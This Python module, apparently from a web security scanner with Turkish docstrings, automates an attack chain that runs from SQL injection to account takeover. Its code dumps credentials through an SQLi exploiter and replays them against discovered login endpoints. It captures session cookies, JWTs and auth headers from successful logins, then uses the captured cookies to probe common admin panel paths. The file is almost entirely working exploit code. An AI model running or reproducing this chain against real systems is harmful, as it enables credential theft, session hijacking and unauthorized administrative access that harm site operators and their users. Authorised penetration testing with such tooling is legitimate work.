"""SQLi -> Credential Dump -> Password Reuse -> ATO zinciri executor'u (kimlik dokumu, giris denemesi,
oturum-token yakalama, admin panel probu).

websecure.core.chain_reactor paketinin parçası (O3 bölme; ChainExploitRunner bu
mixin'lerden oluşur — metot gövdeleri değişmedi)."""
from __future__ import annotations

import re
from typing import (
    Any,
    Dict,
    List,
    Optional,
)
from websecure.core.chain_reactor._model import (
    ChainNode,
    ChainPath,
    _logger,
)
from websecure.core.chain_reactor._exec_base import _ExecutorBase


class _SQLiATOExecutor(_ExecutorBase):
    """SQLi -> Credential Dump -> Password Reuse -> ATO zinciri executor'u (kimlik dokumu, giris denemesi,"""

    def _exec_sqli_to_ato(
        self,
        path: "ChainPath",
        nodes: Dict[str, "ChainNode"],
    ) -> Optional[Dict[str, Any]]:
        """
        Execute SQLi -> Credential Dump -> Password Reuse -> ATO chain.

        Steps:
        1. Dump credentials from the SQLi node via SQLiExploiter.
        2. Attempt login with extracted credentials against login endpoints.
        3. Capture session tokens from successful logins (ATO proof).
        4. Build ATO evidence bundle with session token and admin panel access.
        """
        sqli_node = next(
            (nodes[nid] for nid in path.node_ids if "sqli" in nodes[nid].vuln_type.lower()),
            None,
        )
        if not sqli_node:
            return None

        from websecure.scanners.sqli import SQLiExploiter

        exploiter = SQLiExploiter(session=self.session)
        param = sqli_node.raw.get("parameter", sqli_node.raw.get("param", "id"))
        _logger.info(f"[ChainExploitRunner] SQLi→ATO: dumping credentials from {sqli_node.url}")

        try:
            creds = exploiter.dump_credentials(sqli_node.url, param)
        except Exception as exc:
            _logger.warning(f"[ChainExploitRunner] credential dump failed: {exc!r}")
            return None

        if not creds:
            _logger.info("[ChainExploitRunner] SQLi→ATO: no credentials extracted")
            return None

        _logger.info(f"[ChainExploitRunner] SQLi→ATO: {len(creds)} credential rows dumped")

        # --- Step 2+3: Password reuse + session token capture ---
        login_urls = self._find_login_urls()
        ato_results: List[Dict[str, Any]] = []
        session_tokens: List[Dict[str, Any]] = []

        for cred in creds[:15]:
            username = cred.get("username", "")
            password = cred.get("password", "")
            if not username or not password:
                continue
            for login_url in login_urls[:5]:
                token_info = self._try_login_and_capture_token(login_url, username, password)
                if token_info:
                    ato_results.append({"login_url": login_url, **cred})
                    session_tokens.append(token_info)
                    _logger.info(
                        f"[ChainExploitRunner] ATO confirmed: {username} @ {login_url}"
                    )

        # --- Step 4: Admin panel discovery with captured tokens ---
        admin_access: List[str] = []
        if session_tokens:
            admin_access = self._probe_admin_panels(session_tokens)

        return {
            "type": "SQLi→CredDump→PasswordReuse→ATO Chain",
            "sqli_url": sqli_node.url,
            "sqli_param": param,
            "credentials_extracted": len(creds),
            "credentials": creds[:20],
            "ato_confirmed": ato_results,
            "session_tokens": session_tokens,
            "admin_panels_accessed": admin_access,
            "impact": (
                f"Full database credential extraction ({len(creds)} rows)"
                + (f" + {len(ato_results)} ATO confirmed" if ato_results else "")
                + (f" + {len(admin_access)} admin panels" if admin_access else "")
            ),
            "evidence": {
                "sqli_node": sqli_node.url,
                "cred_sample": creds[:3],
                "ato_sample": ato_results[:3],
            },
        }

    def _try_login_and_capture_token(
        self,
        login_url: str,
        username: str,
        password: str,
    ) -> Optional[Dict[str, Any]]:
        """
        Attempt login and capture session tokens from the response.

        Returns token info dict if login succeeded, None otherwise.
        """
        if not username or not password:
            return None
        fail_indicators = ["invalid", "incorrect", "wrong", "failed", "error", "denied"]
        try:
            resp = self.session.post(
                login_url,
                data={
                    "username": username, "password": password,
                    "email": username, "user": username, "pass": password,
                },
                timeout=10,
                allow_redirects=True,
            )
            if resp.status_code not in (200, 302):
                return None
            body_lower = resp.text.lower()
            if any(f in body_lower for f in fail_indicators):
                return None

            # Extract session cookies
            cookies = {k: v for k, v in resp.cookies.items()}
            # Extract tokens from response headers
            auth_header = resp.headers.get("Authorization", "")
            location = resp.headers.get("Location", "")
            # Extract JWT from response body if present
            jwt_match = re.search(
                r'"(?:token|access_token|jwt|auth_token)"\s*:\s*"([A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]*)"',
                resp.text,
            )
            jwt_token = jwt_match.group(1) if jwt_match else None

            if not cookies and not jwt_token and not auth_header:
                # No token captured — check redirect to dashboard as success indicator
                if resp.status_code == 302 and any(
                    kw in location.lower() for kw in ("dashboard", "admin", "home", "profile")
                ):
                    return {"login_url": login_url, "username": username, "redirect": location}
                return None

            return {
                "login_url": login_url,
                "username": username,
                "session_cookies": cookies,
                "jwt_token": jwt_token,
                "auth_header": auth_header or None,
                "redirect_location": location or None,
            }
        except Exception as exc:
            _logger.debug(f"[ChainExploitRunner] login attempt failed: {exc!r}")
            return None

    def _probe_admin_panels(self, session_tokens: List[Dict[str, Any]]) -> List[str]:
        """
        Probe common admin panel paths using captured session tokens.

        Returns list of accessible admin panel URLs.
        """
        if not session_tokens:
            return []
        token_info = session_tokens[0]
        login_url = token_info.get("login_url", "")
        if not login_url:
            return []

        from urllib.parse import urlparse, urlunparse
        parsed = urlparse(login_url)
        base = urlunparse((parsed.scheme, parsed.netloc, "", "", "", ""))

        admin_paths = [
            "/admin", "/admin/", "/administrator", "/admin/dashboard",
            "/wp-admin", "/panel", "/cpanel", "/manage", "/backend",
            "/admin/users", "/admin/settings",
        ]
        cookies = token_info.get("session_cookies", {})
        accessible: List[str] = []
        for path in admin_paths:
            try:
                r = self.session.get(
                    f"{base}{path}", cookies=cookies, timeout=6, allow_redirects=True,
                )
                if r.status_code == 200 and any(
                    kw in r.text.lower()
                    for kw in ("admin", "dashboard", "logout", "users", "settings")
                ):
                    accessible.append(f"{base}{path}")
                    _logger.info(f"[ChainExploitRunner] Admin panel accessible: {base}{path}")
            except Exception as _swallowed:
                _logger.debug("%s yutuldu: %r", "core.chain_reactor._exec_sqli._probe_admin_panels", _swallowed)
                continue
        return accessible

    def _find_login_urls(self) -> List[str]:
        """Find login endpoints from accumulated scan results."""
        login_pattern = re.compile(r'(?i)/login|/signin|/auth|/account')
        results = self.ctx.get("results", {})
        urls: List[str] = []
        for bucket_data in results.values():
            if isinstance(bucket_data, list):
                for item in bucket_data:
                    if isinstance(item, dict):
                        candidate = item.get("url", "")
                        if candidate and login_pattern.search(candidate):
                            urls.append(candidate)
        return list(dict.fromkeys(urls))[:5]
